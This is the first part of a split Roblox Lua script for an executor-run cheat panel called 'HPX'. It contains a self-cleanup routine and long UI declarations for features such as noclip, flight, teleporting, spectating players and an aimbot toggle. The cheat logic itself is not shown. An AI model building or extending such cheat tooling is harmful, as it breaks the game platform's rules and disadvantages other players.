-- NOTE: THIS FILE IS TOO BIG TO FIT IN ONE SCRIPT SO IT IS SPLIT UP IN THIS FOLDER, COPY EACH SCRIPT AFTER ANOTHER TO FORM THE FULL SCRIPT (EX: Split_1, then Split_2, then Split_3, etc.)-- Generated using RoadToGlory's Converter v1.1 (RoadToGlory#9879)

-- Instances:

local HPX_DEBUG = false
local HPX_PRINT = print
local function hpxLog(...)
	if HPX_DEBUG then HPX_PRINT(...) end
end

-- Limpeza central do HPX: evita duas execucoes do painel e remove somente
-- artefatos criados por ele, sem tocar em interfaces de outros scripts.
local HPX_RUNTIME_KEY = "__HPX_RUNTIME"
local HPX_RUNTIME = {}
local HPX_ENV = type(getgenv) == "function" and getgenv() or _G

local function hpxCall(value, ...)
	if type(value) == "function" then pcall(value, ...) end
end

local function hpxRoots()
	local roots = {}
	local function add(root)
		if root and not table.find(roots, root) then table.insert(roots, root) end
	end
	add(game:GetService("CoreGui"))
	local player = game:GetService("Players").LocalPlayer
	add(player and player:FindFirstChildOfClass("PlayerGui"))
	if type(gethui) == "function" then pcall(function() add(gethui()) end) end
	return roots
end

local function hpxDestroyArtifacts()
	local named = {
		HPXMobileShortcut = true,
		HPXPlayerAlerts = true,
		HPXDrucordAlerts = true,
		HPXGhostPanel_Popup = true,
		FrostznLucky = true,
	}
	for _, root in ipairs(hpxRoots()) do
		for _, child in ipairs(root:GetChildren()) do
			local isPanel = child:IsA("ScreenGui") and child:GetAttribute("HPXRuntime") == true
			if not isPanel and child:IsA("ScreenGui") then
				local main = child:FindFirstChild("mainFrame")
				isPanel = main and (main:FindFirstChild("MenuButtons") or main:FindFirstChild("feedbackFrame")) ~= nil
			end
			if isPanel or named[child.Name] then pcall(function() child:Destroy() end) end
		end
		for _, object in ipairs(root:GetDescendants()) do
			if object.Name == "HPXPumpkinCrosshair" or object.Name == "HPXPumpkinTargetOutline" then
				pcall(function() object:Destroy() end)
			end
		end
	end
	local workspaceFolder = workspace:FindFirstChild("HPX_Fantasmas")
	if workspaceFolder then pcall(function() workspaceFolder:Destroy() end) end
	local soundService = game:GetService("SoundService")
	for _, child in ipairs(soundService:GetChildren()) do
		if child.Name == "HPXButtonHover" or child.Name == "HPXButtonClick"
			or child.Name == "HPXPlayerAlertSound" or child.Name == "HPXDrucordMessageSound"
			or child.Name == "HPXSubaruFlightMusic" then
			pcall(function() child:Destroy() end)
		end
	end
end

function HPX_RUNTIME.shutdown()
	if HPX_RUNTIME.stopped then return end
	HPX_RUNTIME.stopped = true
	local previous = rawget(_G, "HPX_GrimParar")
	hpxCall(previous)
	local ghostBootstrap = rawget(_G, "HPX_GhostBootstrap")
	if type(ghostBootstrap) == "table" then hpxCall(ghostBootstrap.cancel) end
	hpxCall(rawget(_G, "HPX_AzulStop"))
	hpxCall(rawget(_G, "HPX_PresenceStop"))
	hpxCall(rawget(_G, "HPX_FeedbackStop"))
	if type(HPX_ENV.RoVibesAimPanel) == "table" then hpxCall(HPX_ENV.RoVibesAimPanel.Shutdown) end
	HPX_ENV.RoVibesAimPanel = nil
	HPX_ENV.RoVibesPumpkinAimbotActive = nil
	if type(rawget(_G, "HPX_Atalhos")) == "table" then table.clear(rawget(_G, "HPX_Atalhos")) end
	for _, name in ipairs({ "HPX_GrimParar", "HPX_GhostBootstrap", "HPX_AzulStop", "HPX_PresenceStop", "HPX_FeedbackStop", "HPX_MouseSobrePainel", "HPX_GhostPopup" }) do
		rawset(_G, name, nil)
	end
	if HPX_RUNTIME.gui and HPX_RUNTIME.gui.Parent then pcall(function() HPX_RUNTIME.gui:Destroy() end) end
	hpxDestroyArtifacts()
end

local previousRuntime = rawget(_G, HPX_RUNTIME_KEY)
if type(previousRuntime) == "table" and type(previousRuntime.shutdown) == "function" then
	pcall(previousRuntime.shutdown)
end
rawset(_G, HPX_RUNTIME_KEY, HPX_RUNTIME)

local Converted = {
	["_HPX"] = Instance.new("ScreenGui");
	["_mainFrame"] = Instance.new("Frame");
	["_NavegarMenu"] = Instance.new("LocalScript");
	["_FotoPerfil"] = Instance.new("LocalScript");
	["_AlternarPainel"] = Instance.new("LocalScript");
	["_configUS"] = Instance.new("Frame");
	["_NomeJogador"] = Instance.new("LocalScript");
	["_ImageLabel"] = Instance.new("ImageLabel");
	["_UICorner"] = Instance.new("UICorner");
	["_UIStroke"] = Instance.new("UIStroke");
	["_username"] = Instance.new("TextLabel");
	["_UITextSizeConstraint"] = Instance.new("UITextSizeConstraint");
	["_pingLabel"] = Instance.new("TextLabel");
	["_MedirPing"] = Instance.new("LocalScript");
	["_UITextSizeConstraint1"] = Instance.new("UITextSizeConstraint");
	["_fpsLabel"] = Instance.new("TextLabel");
	["_MedirFPS"] = Instance.new("LocalScript");
	["_UITextSizeConstraint2"] = Instance.new("UITextSizeConstraint");
	["_platformLabel"] = Instance.new("TextLabel");
	["_DetectarPlataforma"] = Instance.new("LocalScript");
	["_UITextSizeConstraint3"] = Instance.new("UITextSizeConstraint");
	["_tecla H"] = Instance.new("TextLabel");
	["_UITextSizeConstraint4"] = Instance.new("UITextSizeConstraint");
	["_UICorner1"] = Instance.new("UICorner");
	["_Favoritos"] = Instance.new("Frame");
	["_UIStroke1"] = Instance.new("UIStroke");
	["_UICorner2"] = Instance.new("UICorner");
	["_UIStroke2"] = Instance.new("UIStroke");
	["_Titulo"] = Instance.new("TextLabel");
	["_Limite"] = Instance.new("UITextSizeConstraint");
	["_Contagem"] = Instance.new("TextLabel");
	["_Limite1"] = Instance.new("UITextSizeConstraint");
	["_Dica"] = Instance.new("TextLabel");
	["_Limite2"] = Instance.new("UITextSizeConstraint");
	["_Lista"] = Instance.new("Frame");
	["_Grade"] = Instance.new("UIGridLayout");
	["_Favorito1"] = Instance.new("TextButton");
	["_Limite3"] = Instance.new("UITextSizeConstraint");
	["_Cantos"] = Instance.new("UICorner");
	["_Estrela"] = Instance.new("TextLabel");
	["_Limite4"] = Instance.new("UITextSizeConstraint");
	["_Titulo1"] = Instance.new("TextLabel");
	["_Limite5"] = Instance.new("UITextSizeConstraint");
	["_Tecla"] = Instance.new("TextBox");
	["_UICorner3"] = Instance.new("UICorner");
	["_UITextSizeConstraint5"] = Instance.new("UITextSizeConstraint");
	["_Favorito2"] = Instance.new("TextButton");
	["_Limite6"] = Instance.new("UITextSizeConstraint");
	["_Cantos1"] = Instance.new("UICorner");
	["_Estrela1"] = Instance.new("TextLabel");
	["_Limite7"] = Instance.new("UITextSizeConstraint");
	["_Titulo2"] = Instance.new("TextLabel");
	["_Limite8"] = Instance.new("UITextSizeConstraint");
	["_Tecla1"] = Instance.new("TextBox");
	["_UICorner4"] = Instance.new("UICorner");
	["_UITextSizeConstraint6"] = Instance.new("UITextSizeConstraint");
	["_Favorito3"] = Instance.new("TextButton");
	["_Limite9"] = Instance.new("UITextSizeConstraint");
	["_Cantos2"] = Instance.new("UICorner");
	["_Estrela2"] = Instance.new("TextLabel");
	["_Limite10"] = Instance.new("UITextSizeConstraint");
	["_Titulo3"] = Instance.new("TextLabel");
	["_Limite11"] = Instance.new("UITextSizeConstraint");
	["_Tecla2"] = Instance.new("TextBox");
	["_UICorner5"] = Instance.new("UICorner");
	["_UITextSizeConstraint7"] = Instance.new("UITextSizeConstraint");
	["_Favorito4"] = Instance.new("TextButton");
	["_Limite12"] = Instance.new("UITextSizeConstraint");
	["_Cantos3"] = Instance.new("UICorner");
	["_Estrela3"] = Instance.new("TextLabel");
	["_Limite13"] = Instance.new("UITextSizeConstraint");
	["_Titulo4"] = Instance.new("TextLabel");
	["_Limite14"] = Instance.new("UITextSizeConstraint");
	["_Tecla3"] = Instance.new("TextBox");
	["_UICorner6"] = Instance.new("UICorner");
	["_UITextSizeConstraint8"] = Instance.new("UITextSizeConstraint");
	["_animações"] = Instance.new("Frame");
	["_UICorner7"] = Instance.new("UICorner");
	["_ScrollingFrame"] = Instance.new("ScrollingFrame");
	["_UIPadding"] = Instance.new("UIPadding");
	["_UIGridLayout"] = Instance.new("UIGridLayout");
	["_Jogos"] = Instance.new("Frame");
	["_UICorner8"] = Instance.new("UICorner");
	["_UIPadding1"] = Instance.new("UIPadding");
	["_RoVibes"] = Instance.new("ScrollingFrame");
	["_UICorner9"] = Instance.new("UICorner");
	["_CmdGrimorio"] = Instance.new("TextButton");
	["_AcaoGrimorio"] = Instance.new("LocalScript");
	["_UITextSizeConstraint9"] = Instance.new("UITextSizeConstraint");
	["_UICorner10"] = Instance.new("UICorner");
	["_Titulo5"] = Instance.new("TextLabel");
	["_UITextSizeConstraint10"] = Instance.new("UITextSizeConstraint");
	["_Atalho"] = Instance.new("TextBox");
	["_UICorner11"] = Instance.new("UICorner");
	["_UITextSizeConstraint11"] = Instance.new("UITextSizeConstraint");
	["_UIStroke3"] = Instance.new("UIStroke");
	["_Favoritar"] = Instance.new("TextButton");
	["_Limite15"] = Instance.new("UITextSizeConstraint");
	["_Executar"] = Instance.new("BindableEvent");
	["_UIGridLayout1"] = Instance.new("UIGridLayout");
	["_UIPadding2"] = Instance.new("UIPadding");
	["_CmdLuckyBlock"] = Instance.new("TextButton");
	["_AcaoLuckyBlock"] = Instance.new("LocalScript");
	["_UITextSizeConstraint12"] = Instance.new("UITextSizeConstraint");
	["_UICorner12"] = Instance.new("UICorner");
	["_Titulo6"] = Instance.new("TextLabel");
	["_UITextSizeConstraint13"] = Instance.new("UITextSizeConstraint");
	["_Atalho1"] = Instance.new("TextBox");
	["_UICorner13"] = Instance.new("UICorner");
	["_UITextSizeConstraint14"] = Instance.new("UITextSizeConstraint");
	["_UIStroke4"] = Instance.new("UIStroke");
	["_Favoritar1"] = Instance.new("TextButton");
	["_Limite16"] = Instance.new("UITextSizeConstraint");
	["_Executar1"] = Instance.new("BindableEvent");
	["_CmdBau"] = Instance.new("TextButton");
	["_AcaoBau"] = Instance.new("LocalScript");
	["_UITextSizeConstraint15"] = Instance.new("UITextSizeConstraint");
	["_UICorner14"] = Instance.new("UICorner");
	["_Titulo7"] = Instance.new("TextLabel");
	["_UITextSizeConstraint16"] = Instance.new("UITextSizeConstraint");
	["_Atalho2"] = Instance.new("TextBox");
	["_UICorner15"] = Instance.new("UICorner");
	["_UITextSizeConstraint17"] = Instance.new("UITextSizeConstraint");
	["_UIStroke5"] = Instance.new("UIStroke");
	["_Favoritar2"] = Instance.new("TextButton");
	["_Limite17"] = Instance.new("UITextSizeConstraint");
	["_Executar2"] = Instance.new("BindableEvent");
	["_CmdPumpkin"] = Instance.new("TextButton");
	["_AcaoPumpkin"] = Instance.new("LocalScript");
	["_UITextSizeConstraint18"] = Instance.new("UITextSizeConstraint");
	["_UICorner16"] = Instance.new("UICorner");
	["_Titulo8"] = Instance.new("TextLabel");
	["_UITextSizeConstraint19"] = Instance.new("UITextSizeConstraint");
	["_Atalho3"] = Instance.new("TextBox");
	["_UICorner17"] = Instance.new("UICorner");
	["_UITextSizeConstraint20"] = Instance.new("UITextSizeConstraint");
	["_UIStroke6"] = Instance.new("UIStroke");
	["_Favoritar3"] = Instance.new("TextButton");
	["_Limite18"] = Instance.new("UITextSizeConstraint");
	["_Executar3"] = Instance.new("BindableEvent");
	["_UIListLayout"] = Instance.new("UIListLayout");
	["_Titulo9"] = Instance.new("TextLabel");
	["_UITextSizeConstraint21"] = Instance.new("UITextSizeConstraint");
	["_Jogadores"] = Instance.new("Frame");
	["_ListaJogadores"] = Instance.new("LocalScript");
	["_BuscarJogador"] = Instance.new("TextBox");
	["_FiltrarJogadores"] = Instance.new("LocalScript");
	["_UITextSizeConstraint22"] = Instance.new("UITextSizeConstraint");
	["_UICorner18"] = Instance.new("UICorner");
	["_UICorner19"] = Instance.new("UICorner");
	["_Lista1"] = Instance.new("ScrollingFrame");
	["_Banner"] = Instance.new("TextButton");
	["_UICorner20"] = Instance.new("UICorner");
	["_UIPadding3"] = Instance.new("UIPadding");
	["_UIGridLayout2"] = Instance.new("UIGridLayout");
	["_Comandos"] = Instance.new("ScrollingFrame");
	["_CmdVer"] = Instance.new("TextButton");
	["_AcaoVer"] = Instance.new("LocalScript");
	["_UICorner21"] = Instance.new("UICorner");
	["_UITextSizeConstraint23"] = Instance.new("UITextSizeConstraint");
	["_UIStroke7"] = Instance.new("UIStroke");
	["_Titulo10"] = Instance.new("TextLabel");
	["_UITextSizeConstraint24"] = Instance.new("UITextSizeConstraint");
	["_Atalho4"] = Instance.new("TextBox");
	["_UITextSizeConstraint25"] = Instance.new("UITextSizeConstraint");
	["_UICorner22"] = Instance.new("UICorner");
	["_Favoritar4"] = Instance.new("TextButton");
	["_Limite19"] = Instance.new("UITextSizeConstraint");
	["_Executar4"] = Instance.new("BindableEvent");
	["_CmdSincronizar"] = Instance.new("TextButton");
	["_AcaoSincronizar"] = Instance.new("LocalScript");
	["_UICorner23"] = Instance.new("UICorner");
	["_UITextSizeConstraint26"] = Instance.new("UITextSizeConstraint");
	["_UIStroke8"] = Instance.new("UIStroke");
	["_Titulo11"] = Instance.new("TextLabel");
	["_UITextSizeConstraint27"] = Instance.new("UITextSizeConstraint");
	["_Atalho5"] = Instance.new("TextBox");
	["_UITextSizeConstraint28"] = Instance.new("UITextSizeConstraint");
	["_UICorner24"] = Instance.new("UICorner");
	["_Favoritar5"] = Instance.new("TextButton");
	["_Limite20"] = Instance.new("UITextSizeConstraint");
	["_Executar5"] = Instance.new("BindableEvent");
	["_CmdTeleportar"] = Instance.new("TextButton");
	["_AcaoTeleportar"] = Instance.new("LocalScript");
	["_UICorner25"] = Instance.new("UICorner");
	["_UITextSizeConstraint29"] = Instance.new("UITextSizeConstraint");
	["_UIStroke9"] = Instance.new("UIStroke");
	["_Titulo12"] = Instance.new("TextLabel");
	["_UITextSizeConstraint30"] = Instance.new("UITextSizeConstraint");
	["_Atalho6"] = Instance.new("TextBox");
	["_UITextSizeConstraint31"] = Instance.new("UITextSizeConstraint");
	["_UICorner26"] = Instance.new("UICorner");
	["_Favoritar6"] = Instance.new("TextButton");
	["_Limite21"] = Instance.new("UITextSizeConstraint");
	["_Executar6"] = Instance.new("BindableEvent");
	["_UIGridLayout3"] = Instance.new("UIGridLayout");
	["_CmdCarinho"] = Instance.new("TextButton");
	["_AcaoCarinho"] = Instance.new("LocalScript");
	["_UICorner27"] = Instance.new("UICorner");
	["_UITextSizeConstraint32"] = Instance.new("UITextSizeConstraint");
	["_UIStroke10"] = Instance.new("UIStroke");
	["_Titulo13"] = Instance.new("TextLabel");
	["_UITextSizeConstraint33"] = Instance.new("UITextSizeConstraint");
	["_Atalho7"] = Instance.new("TextBox");
	["_UITextSizeConstraint34"] = Instance.new("UITextSizeConstraint");
	["_UICorner28"] = Instance.new("UICorner");
	["_Favoritar7"] = Instance.new("TextButton");
	["_Limite22"] = Instance.new("UITextSizeConstraint");
	["_Executar7"] = Instance.new("BindableEvent");
	["_UIPadding4"] = Instance.new("UIPadding");
	["_PlayerSelecionado"] = Instance.new("StringValue");
	["_FlyAtivo"] = Instance.new("BoolValue");
	["_UICorner29"] = Instance.new("UICorner");
	["_UIAspectRatioConstraint"] = Instance.new("UIAspectRatioConstraint");
	["_Versao"] = Instance.new("TextLabel");
	["_ChatFrame"] = Instance.new("Frame");
	["_PresencaChat"] = Instance.new("LocalScript");
	["_UICorner30"] = Instance.new("UICorner");
	["_UIPadding5"] = Instance.new("UIPadding");
	["_Chat"] = Instance.new("ImageLabel");
	["_ControlarChat"] = Instance.new("LocalScript");
	["_UICorner31"] = Instance.new("UICorner");
	["_escrita"] = Instance.new("TextBox");
	["_UICorner32"] = Instance.new("UICorner");
	["_UIPadding6"] = Instance.new("UIPadding");
	["_UITextSizeConstraint35"] = Instance.new("UITextSizeConstraint");
	["_Enviar"] = Instance.new("ImageButton");
	["_UICorner33"] = Instance.new("UICorner");
	["_ImageLabel1"] = Instance.new("ImageLabel");
	["_UIAspectRatioConstraint1"] = Instance.new("UIAspectRatioConstraint");
	["_UIListLayout1"] = Instance.new("UIListLayout");
	["_hpx"] = Instance.new("TextLabel");
	["_Movimento"] = Instance.new("Frame");
	["_ComandosHPX"] = Instance.new("LocalScript");
	["_UICorner34"] = Instance.new("UICorner");
	["_Acoes"] = Instance.new("ScrollingFrame");
	["_UIGridLayout4"] = Instance.new("UIGridLayout");
	["_UIPadding7"] = Instance.new("UIPadding");
	["_CmdReverso"] = Instance.new("TextButton");
	["_AcaoReverso"] = Instance.new("LocalScript");
	["_UICorner35"] = Instance.new("UICorner");
	["_Atalho8"] = Instance.new("TextBox");
	["_UITextSizeConstraint36"] = Instance.new("UITextSizeConstraint");
	["_UICorner36"] = Instance.new("UICorner");
	["_UITextSizeConstraint37"] = Instance.new("UITextSizeConstraint");
	["_UIStroke11"] = Instance.new("UIStroke");
	["_Titulo14"] = Instance.new("TextLabel");
	["_UITextSizeConstraint38"] = Instance.new("UITextSizeConstraint");
	["_Favoritar8"] = Instance.new("TextButton");
	["_Limite23"] = Instance.new("UITextSizeConstraint");
	["_Executar8"] = Instance.new("BindableEvent");
	["_CmdCliqueTP"] = Instance.new("TextButton");
	["_AcaoCliqueTP"] = Instance.new("LocalScript");
	["_UICorner37"] = Instance.new("UICorner");
	["_Atalho9"] = Instance.new("TextBox");
	["_UITextSizeConstraint39"] = Instance.new("UITextSizeConstraint");
	["_UICorner38"] = Instance.new("UICorner");
	["_UITextSizeConstraint40"] = Instance.new("UITextSizeConstraint");
	["_Titulo15"] = Instance.new("TextLabel");
	["_UITextSizeConstraint41"] = Instance.new("UITextSizeConstraint");
	["_UIStroke12"] = Instance.new("UIStroke");
	["_Favoritar9"] = Instance.new("TextButton");
	["_Limite24"] = Instance.new("UITextSizeConstraint");
	["_Executar9"] = Instance.new("BindableEvent");
	["_CmdEspiao"] = Instance.new("TextButton");
	["_AcaoEspiao"] = Instance.new("LocalScript");
	["_UICorner39"] = Instance.new("UICorner");
	["_Atalho10"] = Instance.new("TextBox");
	["_UITextSizeConstraint42"] = Instance.new("UITextSizeConstraint");
	["_UICorner40"] = Instance.new("UICorner");
	["_UITextSizeConstraint43"] = Instance.new("UITextSizeConstraint");
	["_UIStroke13"] = Instance.new("UIStroke");
	["_Titulo16"] = Instance.new("TextLabel");
	["_UITextSizeConstraint44"] = Instance.new("UITextSizeConstraint");
	["_Favoritar10"] = Instance.new("TextButton");
	["_Limite25"] = Instance.new("UITextSizeConstraint");
	["_Executar10"] = Instance.new("BindableEvent");
	["_CmdNoclip"] = Instance.new("TextButton");
	["_AcaoNoclip"] = Instance.new("LocalScript");
	["_UITextSizeConstraint45"] = Instance.new("UITextSizeConstraint");
	["_UICorner41"] = Instance.new("UICorner");
	["_Titulo17"] = Instance.new("TextLabel");
	["_UITextSizeConstraint46"] = Instance.new("UITextSizeConstraint");
	["_Atalho11"] = Instance.new("TextBox");
	["_UICorner42"] = Instance.new("UICorner");
	["_UITextSizeConstraint47"] = Instance.new("UITextSizeConstraint");
	["_UIStroke14"] = Instance.new("UIStroke");
	["_Favoritar11"] = Instance.new("TextButton");
	["_Limite26"] = Instance.new("UITextSizeConstraint");
	["_Executar11"] = Instance.new("BindableEvent");
	["_UICorner43"] = Instance.new("UICorner");
	["_CmdFantasma"] = Instance.new("TextButton");
	["_AcaoFantasma"] = Instance.new("LocalScript");
	["_UITextSizeConstraint48"] = Instance.new("UITextSizeConstraint");
	["_UICorner44"] = Instance.new("UICorner");
	["_Titulo18"] = Instance.new("TextLabel");
	["_UITextSizeConstraint49"] = Instance.new("UITextSizeConstraint");
	["_Atalho12"] = Instance.new("TextBox");
	["_UICorner45"] = Instance.new("UICorner");
	["_UITextSizeConstraint50"] = Instance.new("UITextSizeConstraint");
	["_UIStroke15"] = Instance.new("UIStroke");
	["_Favoritar12"] = Instance.new("TextButton");
	["_Limite27"] = Instance.new("UITextSizeConstraint");
	["_Executar12"] = Instance.new("BindableEvent");
	["_CmdVoar"] = Instance.new("TextButton");
	["_AcaoVoar"] = Instance.new("LocalScript");
	["_UITextSizeConstraint51"] = Instance.new("UITextSizeConstraint");
	["_UICorner46"] = Instance.new("UICorner");
	["_Titulo19"] = Instance.new("TextLabel");
	["_UITextSizeConstraint52"] = Instance.new("UITextSizeConstraint");
	["_Atalho13"] = Instance.new("TextBox");
	["_UICorner47"] = Instance.new("UICorner");
	["_UITextSizeConstraint53"] = Instance.new("UITextSizeConstraint");
	["_UIStroke16"] = Instance.new("UIStroke");
	["_Favoritar13"] = Instance.new("TextButton");
	["_Limite28"] = Instance.new("UITextSizeConstraint");
	["_Executar13"] = Instance.new("BindableEvent");
	["_CmdEmotes"] = Instance.new("TextButton");
	["_AcaoEmotes"] = Instance.new("LocalScript");
	["_UITextSizeConstraint54"] = Instance.new("UITextSizeConstraint");
	["_UICorner48"] = Instance.new("UICorner");
	["_Titulo20"] = Instance.new("TextLabel");
	["_UITextSizeConstraint55"] = Instance.new("UITextSizeConstraint");
	["_Atalho14"] = Instance.new("TextBox");
	["_UICorner49"] = Instance.new("UICorner");
	["_UITextSizeConstraint56"] = Instance.new("UITextSizeConstraint");
	["_UIStroke17"] = Instance.new("UIStroke");
	["_Favoritar14"] = Instance.new("TextButton");
	["_Limite29"] = Instance.new("UITextSizeConstraint");
	["_Executar14"] = Instance.new("BindableEvent");
	["_CmdAndarAgua"] = Instance.new("TextButton");
	["_AcaoAndarAgua"] = Instance.new("LocalScript");
	["_UITextSizeConstraint57"] = Instance.new("UITextSizeConstraint");
	["_UICorner50"] = Instance.new("UICorner");
	["_Titulo21"] = Instance.new("TextLabel");
	["_UITextSizeConstraint58"] = Instance.new("UITextSizeConstraint");
	["_Atalho15"] = Instance.new("TextBox");
	["_UICorner51"] = Instance.new("UICorner");
	["_UITextSizeConstraint59"] = Instance.new("UITextSizeConstraint");
	["_UIStroke18"] = Instance.new("UIStroke");
	["_Favoritar15"] = Instance.new("TextButton");
	["_Limite30"] = Instance.new("UITextSizeConstraint");
	["_Executar15"] = Instance.new("BindableEvent");
	["_CmdCameraLivre"] = Instance.new("TextButton");
	["_AcaoCameraLivre"] = Instance.new("LocalScript");
	["_UITextSizeConstraint60"] = Instance.new("UITextSizeConstraint");
	["_UICorner52"] = Instance.new("UICorner");
	["_Titulo22"] = Instance.new("TextLabel");
	["_UITextSizeConstraint61"] = Instance.new("UITextSizeConstraint");
	["_Atalho16"] = Instance.new("TextBox");
	["_UICorner53"] = Instance.new("UICorner");
	["_UITextSizeConstraint62"] = Instance.new("UITextSizeConstraint");
	["_UIStroke19"] = Instance.new("UIStroke");
	["_Favoritar16"] = Instance.new("TextButton");
	["_Limite31"] = Instance.new("UITextSizeConstraint");
	["_Executar16"] = Instance.new("BindableEvent");
	["_CmdMarcar"] = Instance.new("TextButton");
	["_AcaoMarcar"] = Instance.new("LocalScript");
	["_UITextSizeConstraint63"] = Instance.new("UITextSizeConstraint");
	["_UICorner54"] = Instance.new("UICorner");
	["_Titulo23"] = Instance.new("TextLabel");
	["_UITextSizeConstraint64"] = Instance.new("UITextSizeConstraint");
	["_Atalho17"] = Instance.new("TextBox");
	["_UICorner55"] = Instance.new("UICorner");
	["_UITextSizeConstraint65"] = Instance.new("UITextSizeConstraint");
	["_UIStroke20"] = Instance.new("UIStroke");
	["_Favoritar17"] = Instance.new("TextButton");
	["_Limite32"] = Instance.new("UITextSizeConstraint");
	["_Executar17"] = Instance.new("BindableEvent");
	["_UIListLayout2"] = Instance.new("UIListLayout");
	["_Ajustes"] = Instance.new("ScrollingFrame");
	["_UIPadding8"] = Instance.new("UIPadding");
	["_CmdCorrer"] = Instance.new("TextButton");
	["_AcaoCorrer"] = Instance.new("LocalScript");
	["_UITextSizeConstraint66"] = Instance.new("UITextSizeConstraint");
	["_UICorner56"] = Instance.new("UICorner");
	["_UIStroke21"] = Instance.new("UIStroke");
	["_Titulo24"] = Instance.new("TextLabel");
	["_UITextSizeConstraint67"] = Instance.new("UITextSizeConstraint");
	["_Atalho18"] = Instance.new("TextBox");
	["_UITextSizeConstraint68"] = Instance.new("UITextSizeConstraint");
	["_UICorner57"] = Instance.new("UICorner");
	["_Favoritar18"] = Instance.new("TextButton");
	["_Limite33"] = Instance.new("UITextSizeConstraint");
	["_Executar18"] = Instance.new("BindableEvent");
	["_CmdGirar"] = Instance.new("TextButton");
	["_AcaoGirar"] = Instance.new("LocalScript");
	["_UITextSizeConstraint69"] = Instance.new("UITextSizeConstraint");
	["_UICorner58"] = Instance.new("UICorner");
	["_UIStroke22"] = Instance.new("UIStroke");
	["_Titulo25"] = Instance.new("TextLabel");
	["_UITextSizeConstraint70"] = Instance.new("UITextSizeConstraint");
	["_Atalho19"] = Instance.new("TextBox");
	["_UITextSizeConstraint71"] = Instance.new("UITextSizeConstraint");
	["_UICorner59"] = Instance.new("UICorner");
	["_Favoritar19"] = Instance.new("TextButton");
	["_Limite34"] = Instance.new("UITextSizeConstraint");
	["_Executar19"] = Instance.new("BindableEvent");
	["_UICorner60"] = Instance.new("UICorner");
	["_UIGridLayout5"] = Instance.new("UIGridLayout");
	["_UIPadding9"] = Instance.new("UIPadding");
	["_menu"] = Instance.new("ScrollingFrame");
	["_MenuJogos"] = Instance.new("TextButton");
	["_UICorner61"] = Instance.new("UICorner");
	["_UITextSizeConstraint72"] = Instance.new("UITextSizeConstraint");
	["_TextLabel"] = Instance.new("TextLabel");
	["_UIStroke23"] = Instance.new("UIStroke");
	["_MenuJogadores"] = Instance.new("TextButton");
	["_UICorner62"] = Instance.new("UICorner");
	["_UITextSizeConstraint73"] = Instance.new("UITextSizeConstraint");
	["_TextLabel1"] = Instance.new("TextLabel");
	["_UIStroke24"] = Instance.new("UIStroke");
	["_animaButton"] = Instance.new("TextButton");
	["_UICorner63"] = Instance.new("UICorner");
	["_UITextSizeConstraint74"] = Instance.new("UITextSizeConstraint");
	["_TextLabel2"] = Instance.new("TextLabel");
	["_UIStroke25"] = Instance.new("UIStroke");
	["_MenuMovimento"] = Instance.new("TextButton");
	["_UICorner64"] = Instance.new("UICorner");
	["_UITextSizeConstraint75"] = Instance.new("UITextSizeConstraint");
	["_TextLabel3"] = Instance.new("TextLabel");
	["_UIStroke26"] = Instance.new("UIStroke");
	["_ConfigButton"] = Instance.new("TextButton");
	["_UICorner65"] = Instance.new("UICorner");
	["_UITextSizeConstraint76"] = Instance.new("UITextSizeConstraint");
	["_TextLabel4"] = Instance.new("TextLabel");
	["_UIStroke27"] = Instance.new("UIStroke");
	["_ChatButton"] = Instance.new("TextButton");
	["_UICorner66"] = Instance.new("UICorner");
	["_UITextSizeConstraint77"] = Instance.new("UITextSizeConstraint");
	["_TextLabel5"] = Instance.new("TextLabel");
	["_UIStroke28"] = Instance.new("UIStroke");
	["_UIPadding10"] = Instance.new("UIPadding");
	["_UIListLayout3"] = Instance.new("UIListLayout");
	["_UICorner67"] = Instance.new("UICorner");
	["_feedbackButton"] = Instance.new("TextButton");
	["_UICorner68"] = Instance.new("UICorner");
	["_UITextSizeConstraint78"] = Instance.new("UITextSizeConstraint");
	["_TextLabel6"] = Instance.new("TextLabel");
	["_UIStroke29"] = Instance.new("UIStroke");
	["_temasButton"] = Instance.new("TextButton");
	["_UICorner69"] = Instance.new("UICorner");
	["_UITextSizeConstraint79"] = Instance.new("UITextSizeConstraint");
	["_TextLabel7"] = Instance.new("TextLabel");
	["_UIStroke30"] = Instance.new("UIStroke");
	["_UIGradient"] = Instance.new("UIGradient");
	["_danceButton"] = Instance.new("TextButton");
	["_UICorner70"] = Instance.new("UICorner");
	["_UITextSizeConstraint80"] = Instance.new("UITextSizeConstraint");
	["_TextLabel8"] = Instance.new("TextLabel");
	["_UIStroke31"] = Instance.new("UIStroke");
	["_feedbackFrame"] = Instance.new("Frame");
	["_EnviarFeedback"] = Instance.new("LocalScript");
	["_UIAspectRatioConstraint2"] = Instance.new("UIAspectRatioConstraint");
	["_TextLabel9"] = Instance.new("TextLabel");
	["_UIStroke32"] = Instance.new("UIStroke");
	["_UITextSizeConstraint81"] = Instance.new("UITextSizeConstraint");
	["_TextLabel10"] = Instance.new("TextLabel");
	["_UITextSizeConstraint82"] = Instance.new("UITextSizeConstraint");
	["_escrita1"] = Instance.new("TextBox");
	["_UIPadding11"] = Instance.new("UIPadding");
	["_UITextSizeConstraint83"] = Instance.new("UITextSizeConstraint");
	["_UICorner71"] = Instance.new("UICorner");
	["_UIStroke33"] = Instance.new("UIStroke");
	["_UIStroke34"] = Instance.new("UIStroke");
	["_EnviarFeed"] = Instance.new("TextButton");
	["_UICorner72"] = Instance.new("UICorner");
	["_UITextSizeConstraint84"] = Instance.new("UITextSizeConstraint");
	["_UIPadding12"] = Instance.new("UIPadding");
	["_UIPadding13"] = Instance.new("UIPadding");
	["_UIListLayout4"] = Instance.new("UIListLayout");
	["_UIGradient1"] = Instance.new("UIGradient");
	["_UICorner73"] = Instance.new("UICorner");
	["_Temas"] = Instance.new("Frame");
	["_UICorner74"] = Instance.new("UICorner");
	["_framestema"] = Instance.new("Frame");
	["_AplicarTemas"] = Instance.new("LocalScript");
	["_UICorner75"] = Instance.new("UICorner");
	["_UIAspectRatioConstraint3"] = Instance.new("UIAspectRatioConstraint");
	["_UIPadding14"] = Instance.new("UIPadding");
	["_AbrirSecao"] = Instance.new("BindableEvent");
	["_Dance"] = Instance.new("Frame");
	["_DancasHPX"] = Instance.new("LocalScript");
	["_UICorner76"] = Instance.new("UICorner");
	["_ScrollingFrame1"] = Instance.new("ScrollingFrame");
	["_UIPadding15"] = Instance.new("UIPadding");
	["_UIGridLayout6"] = Instance.new("UIGridLayout");
	["_Snowman"] = Instance.new("TextButton");
	["_UITextSizeConstraint85"] = Instance.new("UITextSizeConstraint");
	["_UICorner77"] = Instance.new("UICorner");
	["_Titulo26"] = Instance.new("TextLabel");
	["_UITextSizeConstraint86"] = Instance.new("UITextSizeConstraint");
